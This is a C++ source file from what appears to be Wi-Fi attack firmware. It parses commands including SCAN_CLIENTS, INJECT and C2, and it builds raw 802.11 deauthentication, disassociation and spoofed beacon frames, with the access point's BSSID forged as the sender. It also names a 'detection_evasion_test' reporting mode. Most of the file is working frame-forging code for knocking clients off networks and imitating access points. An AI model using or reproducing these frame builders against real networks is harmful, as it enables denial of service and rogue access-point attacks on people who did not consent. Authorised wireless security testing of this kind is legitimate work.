// src/protocol.cpp
#include "protocol.h"
#include <string.h>
#include <stdio.h>

namespace proto {

Cmd parse_cmd(const char* s) {
  if (!strcmp(s, "HELLO"))        return Cmd::HELLO;
  if (!strcmp(s, "PING"))         return Cmd::PING;
  if (!strcmp(s, "STATUS"))       return Cmd::STATUS;
  if (!strcmp(s, "SCAN_APS"))     return Cmd::SCAN_APS;
  if (!strcmp(s, "SCAN_CLIENTS")) return Cmd::SCAN_CLIENTS;
  if (!strcmp(s, "RUN_TEST"))     return Cmd::RUN_TEST;
  if (!strcmp(s, "STOP"))         return Cmd::STOP;
  if (!strcmp(s, "INJECT"))       return Cmd::INJECT;
  if (!strcmp(s, "SET"))          return Cmd::SET;
  if (!strcmp(s, "GET"))          return Cmd::GET;
  if (!strcmp(s, "C2"))           return Cmd::C2;
  return Cmd::UNKNOWN;
}

const char* err_name(Err e) {
  switch (e) {
    case Err::OK:                 return "OK";
    case Err::INVALID_MAC:        return "INVALID_MAC";
    case Err::INVALID_ARGS:       return "INVALID_ARGS";
    case Err::TIMEOUT:            return "TIMEOUT";
    case Err::UNSUPPORTED_BAND:   return "UNSUPPORTED_BAND";
    case Err::UNSUPPORTED_TARGET: return "UNSUPPORTED_TARGET";
    case Err::NOT_READY:          return "NOT_READY";
    case Err::BUSY:               return "BUSY";
    case Err::DENIED:             return "DENIED";
    default:                      return "INTERNAL";
  }
}

const char* report_mode_name(ReportMode m) {
  return m == ReportMode::EVASION_TEST ? "detection_evasion_test"
                                       : "packet_loss_validation";
}

static int hexv(char c) {
  if (c >= '0' && c <= '9') return c - '0';
  if (c >= 'a' && c <= 'f') return c - 'a' + 10;
  if (c >= 'A' && c <= 'F') return c - 'A' + 10;
  return -1;
}

bool parse_mac(const char* s, uint8_t out[6]) {
  if (!s) return false;
  int idx = 0;
  for (int i = 0; i < 6; ++i) {
    while (s[idx] == ':' || s[idx] == '-') ++idx;
    int hi = hexv(s[idx++]); if (hi < 0) return false;
    int lo = hexv(s[idx++]); if (lo < 0) return false;
    out[i] = (uint8_t)((hi << 4) | lo);
  }
  return true;
}

void mac_to_str(const uint8_t m[6], char* out) {
  snprintf(out, 18, "%02X:%02X:%02X:%02X:%02X:%02X",
           m[0], m[1], m[2], m[3], m[4], m[5]);
}

static void put16le(uint8_t* p, uint16_t v) { p[0] = v & 0xFF; p[1] = v >> 8; }

size_t build_deauth(uint8_t* b, size_t cap,
                    const uint8_t bssid[6], const uint8_t sta[6], uint16_t reason) {
  if (cap < 26) return 0;
  memset(b, 0, 26);
  b[0] = 0xC0; b[1] = 0x00;              // mgmt, subtype 12 (deauth)
  memcpy(b + 4,  sta,   6);              // DA = station
  memcpy(b + 10, bssid, 6);              // SA = BSSID
  memcpy(b + 16, bssid, 6);              // BSSID
  put16le(b + 24, reason);
  return 26;
}

size_t build_disassoc(uint8_t* b, size_t cap,
                      const uint8_t bssid[6], const uint8_t sta[6], uint16_t reason) {
  if (cap < 26) return 0;
  memset(b, 0, 26);
  b[0] = 0xA0; b[1] = 0x00;              // mgmt, subtype 10 (disassoc)
  memcpy(b + 4,  sta,   6);
  memcpy(b + 10, bssid, 6);
  memcpy(b + 16, bssid, 6);
  put16le(b + 24, reason);
  return 26;
}

size_t build_beacon(uint8_t* b, size_t cap,
                    const uint8_t bssid[6], const uint8_t ssid[32],
                    uint8_t ssid_len, uint8_t channel) {
  if (cap < 24 + 12 + 2 + ssid_len + 3 + 3) return 0;
  size_t o = 0;
  b[o++] = 0x80; b[o++] = 0x00;          // mgmt, subtype 8 (beacon)
  b[o++] = 0x00; b[o++] = 0x00;          // duration
  memset(b + o, 0xFF, 6); o += 6;        // DA broadcast
  memcpy(b + o, bssid, 6); o += 6;       // SA
  memcpy(b + o, bssid, 6); o += 6;       // BSSID
  b[o++] = 0x00; b[o++] = 0x00;          // seq
  memset(b + o, 0, 8); o += 8;           // timestamp
  put16le(b + o, 100); o += 2;           // beacon interval 100 TU
  put16le(b + o, 0x0001); o += 2;        // capability ESS
  b[o++] = 0; b[o++] = ssid_len;         // SSID tag 0
  memcpy(b + o, ssid, ssid_len); o += ssid_len;
  b[o++] = 1; b[o++] = 4;                // supported rates tag 1
  b[o++] = 0x82; b[o++] = 0x84; b[o++] = 0x8B; b[o++] = 0x96;
  b[o++] = 3; b[o++] = 1; b[o++] = channel;  // DS param tag 3
  return o;
}

} // namespace proto
